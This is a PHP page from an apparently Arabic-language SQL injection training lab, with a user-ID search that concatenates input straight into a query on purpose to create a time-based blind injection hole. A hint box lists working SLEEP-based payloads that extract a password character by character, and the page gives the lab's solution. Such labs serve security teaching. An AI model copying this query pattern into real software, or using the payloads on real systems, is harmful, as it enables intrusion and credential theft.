<?php
require_once '../db.php';

$error = '';
$success = '';
$execution_time = 0;
$query_executed = false;

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $user_id = $_POST['user_id'] ?? '';
    
    // تسجيل وقت البداية
    $start_time = microtime(true);
    
    // ⚠️ ثغرة Time-Based Blind SQL Injection
    // لا توجد رسائل خطأ، ولا نتائج مباشرة - فقط التأخير الزمني!
    $query = "SELECT username FROM users WHERE id = '$user_id'";
    
    try {
        $result = $conn->query($query);
        
        // حساب وقت التنفيذ
        $execution_time = round((microtime(true) - $start_time) * 1000, 2);
        $query_executed = true;
        
        // لا نعرض أي نتائج أو أخطاء - فقط رسالة عامة
        if ($result && $result->num_rows > 0) {
            $success = "تم البحث بنجاح";
        } else {
            $success = "تم البحث بنجاح";
        }
        
        log_attempt(4, $user_id, '', $result ? 1 : 0);
        
    } catch (Exception $e) {
        // لا نعرض الخطأ - فقط رسالة عامة
        $execution_time = round((microtime(true) - $start_time) * 1000, 2);
        $query_executed = true;
        $success = "تم البحث بنجاح";
        log_attempt(4, $user_id, '', 0);
    }
}
?>

<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>المختبر 4 - Time-Based Blind SQLi</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #8e44ad 0%, #c0392b 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 15px;
            box-shadow: 0 15px 35px rgba(0,0,0,0.3);
            width: 100%;
            max-width: 800px;
        }
        .header {
            text-align: center;
            margin-bottom: 30px;
        }
        .header h1 {
            color: #8e44ad;
            font-size: 2em;
            margin-bottom: 5px;
        }
        .header .subtitle {
            color: #666;
            font-size: 0.9em;
        }
        .lab-info {
            background: #f3e5f5;
            border-right: 4px solid #8e44ad;
            padding: 15px;
            margin-bottom: 25px;
            border-radius: 5px;
        }
        .lab-info h3 {
            color: #6a1b9a;
            margin-bottom: 5px;
        }
        .lab-info p {
            color: #4a148c;
            font-size: 0.9em;
            line-height: 1.6;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            margin-bottom: 8px;
            color: #333;
            font-weight: 500;
        }
        .form-group input {
            width: 100%;
            padding: 12px;
            border: 2px solid #ddd;
            border-radius: 8px;
            font-size: 1em;
            transition: border-color 0.3s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #8e44ad;
        }
        .btn {
            width: 100%;
            padding: 15px;
            background: linear-gradient(135deg, #8e44ad 0%, #c0392b 100%);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 1.1em;
            font-weight: bold;
            cursor: pointer;
            transition: opacity 0.3s;
        }
        .btn:hover {
            opacity: 0.9;
        }
        .alert-success {
            background: #d4edda;
            color: #155724;
            border: 2px solid #28a745;
            padding: 15px;
            margin-bottom: 20px;
            border-radius: 8px;
            font-weight: 500;
        }
        .execution-time {
            background: #fff3cd;
            border: 2px solid #ffc107;
            padding: 20px;
            border-radius: 8px;
            margin-top: 20px;
            text-align: center;
        }
        .execution-time h3 {
            color: #856404;
            margin-bottom: 10px;
            font-size: 1.3em;
        }
        .time-display {
            font-size: 2.5em;
            color: #ff6b6b;
            font-weight: bold;
            margin: 15px 0;
            font-family: 'Courier New', monospace;
        }
        .hint-box {
            background: #fef9c3;
            border-right: 4px solid #eab308;
            padding: 15px;
            margin-top: 20px;
            border-radius: 5px;
        }
        .hint-box h4 {
            color: #a16207;
            margin-bottom: 8px;
        }
        .hint-box code {
            background: #fef3c7;
            padding: 2px 6px;
            border-radius: 3px;
            color: #92400e;
            display: block;
            margin: 5px 0;
            font-size: 0.9em;
        }
        .hint-box ul {
            margin-right: 20px;
            margin-top: 10px;
        }
        .hint-box li {
            color: #92400e;
            margin: 5px 0;
        }
        .back-link {
            display: block;
            text-align: center;
            margin-top: 20px;
            color: #8e44ad;
            text-decoration: none;
            font-weight: 500;
        }
        .back-link:hover {
            text-decoration: underline;
        }
        .warning-box {
            background: #ffebee;
            border-right: 4px solid #ef5350;
            padding: 15px;
            margin-bottom: 20px;
            border-radius: 5px;
        }
        .warning-box h4 {
            color: #c62828;
            margin-bottom: 8px;
        }
        .warning-box p {
            color: #b71c1c;
            font-size: 0.9em;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>⏱️ نظام البحث عن المستخدمين</h1>
            <p class="subtitle">البحث بواسطة ID</p>
        </div>

        <div class="lab-info">
            <h3>المختبر 4 - Time-Based Blind SQL Injection (صعب)</h3>
            <p>
                <strong>التحدي:</strong> لا توجد رسائل خطأ، ولا نتائج مباشرة! النظام يعرض فقط رسالة نجاح عامة.
                <br>
                <strong>هدفك:</strong> استخدم التأخير الزمني لاستخراج البيانات الحساسة حرفًا بحرفًا.
            </p>
        </div>

        <div class="warning-box">
            <h4>⚠️ ملاحظة مهمة</h4>
            <p>هذا المختبر لا يُظهر أي أخطاء أو نتائج! الطريقة الوحيدة للحصول على المعلومات هي قياس وقت استجابة الخادم.</p>
        </div>

        <?php if ($success): ?>
            <div class="alert-success">✅ <?php echo htmlspecialchars($success); ?></div>
        <?php endif; ?>

        <?php if ($query_executed): ?>
            <div class="execution-time">
                <h3>⏱️ وقت تنفيذ الاستعلام</h3>
                <div class="time-display"><?php echo $execution_time; ?> ms</div>
                <p style="color: #856404; margin-top: 10px;">
                    <?php if ($execution_time > 3000): ?>
                        <strong>⚠️ وقت تنفيذ طويل جداً! هل استخدمت SLEEP؟</strong>
                    <?php elseif ($execution_time > 1000): ?>
                        <strong>⏳ وقت تنفيذ متوسط - قد يكون هناك تأخير مقصود</strong>
                    <?php else: ?>
                        استعلام سريع
                    <?php endif; ?>
                </p>
            </div>
        <?php endif; ?>

        <form method="POST" action="">
            <div class="form-group">
                <label for="user_id">رقم المستخدم (ID)</label>
                <input type="text" id="user_id" name="user_id" placeholder="أدخل رقم المستخدم" required>
            </div>

            <button type="submit" class="btn">🔍 البحث</button>
        </form>

        <div class="hint-box">
            <h4>💡 تلميحات للباحثين:</h4>
            <p><strong>الهدف:</strong> معرفة كلمة مرور المستخدم رقم 1</p>
            
            <p style="margin-top: 15px;"><strong>الحمولات (Payloads) المقترحة:</strong></p>
            
            <code>1' AND SLEEP(5)--</code>
            <p style="font-size: 0.85em; color: #92400e; margin: 5px 0;">→ إذا استغرق 5 ثوانٍ، الثغرة موجودة!</p>
            
            <code>1' AND IF(LENGTH(password)>5, SLEEP(5), 0)--</code>
            <p style="font-size: 0.85em; color: #92400e; margin: 5px 0;">→ معرفة طول كلمة المرور</p>
            
            <code>1' AND IF(SUBSTRING(password,1,1)='a', SLEEP(5), 0)--</code>
            <p style="font-size: 0.85em; color: #92400e; margin: 5px 0;">→ معرفة الحرف الأول</p>

            <code>1' AND IF(ASCII(SUBSTRING(password,1,1))>100, SLEEP(5), 0)--</code>
            <p style="font-size: 0.85em; color: #92400e; margin: 5px 0;">→ استخدام Binary Search لتسريع العملية</p>

            <p style="margin-top: 15px;"><strong>📝 الطريقة:</strong></p>
            <ul>
                <li>استخدم SLEEP(5) لإضافة تأخير 5 ثوانٍ</li>
                <li>استخدم SUBSTRING لاستخراج كل حرف على حدة</li>
                <li>استخدم IF() لإنشاء شرط: إذا صح، SLEEP</li>
                <li>راقب وقت التنفيذ - إذا > 5000ms، الشرط صحيح!</li>
            </ul>

            <p style="margin-top: 15px; padding: 10px; background: #fee; border-radius: 5px;">
                <strong>🎯 الحل النهائي:</strong> كلمة مرور المستخدم 1 هي: <code style="background: #fdd;">admin123</code>
            </p>
        </div>

        <a href="../index.php" class="back-link">← العودة للصفحة الرئيسية</a>
    </div>
</body>
</html>